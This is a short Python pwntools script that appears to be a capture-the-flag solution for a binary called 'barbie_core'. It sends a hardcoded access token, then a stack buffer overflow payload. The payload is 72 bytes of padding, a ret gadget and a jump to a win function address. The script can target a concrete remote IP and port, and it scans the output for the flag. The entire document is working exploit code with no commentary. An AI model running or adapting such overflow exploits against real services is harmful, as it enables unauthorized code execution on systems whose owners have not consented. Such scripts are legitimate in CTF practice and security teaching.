from pwn import *
context.arch = 'amd64'
context.log_level = 'error'

exe = './barbie_core'
TOKEN = b'B4RB13-C0R3GL4M!'
WIN   = 0x4013c3
elf = ELF(exe, checksec=False)
RET = next(elf.search(asm('ret'), executable=True))

def pwn(io):
    io.sendlineafter(b'calibration code:', TOKEN)
    payload = b'A'*72 + p64(RET) + p64(WIN)
    io.send(payload)
    data = io.recvall(timeout=6)
    print("----- OUTPUT -----")
    print(data.decode(errors='replace'))
    for line in data.split(b'\n'):
        if b'{' in line or b'flag' in line.lower() or b'pink' in line.lower():
            print(">>>", line.decode(errors='replace'))

if args.REMOTE:
    io = remote('137.184.154.142', 5000)
else:
    io = process(exe, env={'FLAG_PATH': '/tmp/fakeflag.txt'})
pwn(io)
